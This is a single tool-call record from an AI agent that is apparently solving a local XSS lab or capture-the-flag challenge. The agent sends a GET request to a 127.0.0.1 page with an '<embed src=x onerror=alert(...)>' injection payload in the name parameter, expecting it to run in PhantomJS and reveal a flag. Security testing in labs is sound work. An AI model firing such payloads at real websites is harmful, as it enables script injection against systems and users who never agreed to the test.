# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, embed onerror fires during resource loading phase which should execute before PhantomJS page.open callback","directly_call_identifier":"embed_onerror_phantomjs","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"GET","query-params":"name=\u003cembed src=x onerror=alert('XSS')\u003e","redirect-times":3,"show-request":"yes","timeout":15,"url":"http://127.0.0.1:32831/page"},"next_movements":[{"id":"marquee_flag_verify","op":"doing"}]}
```

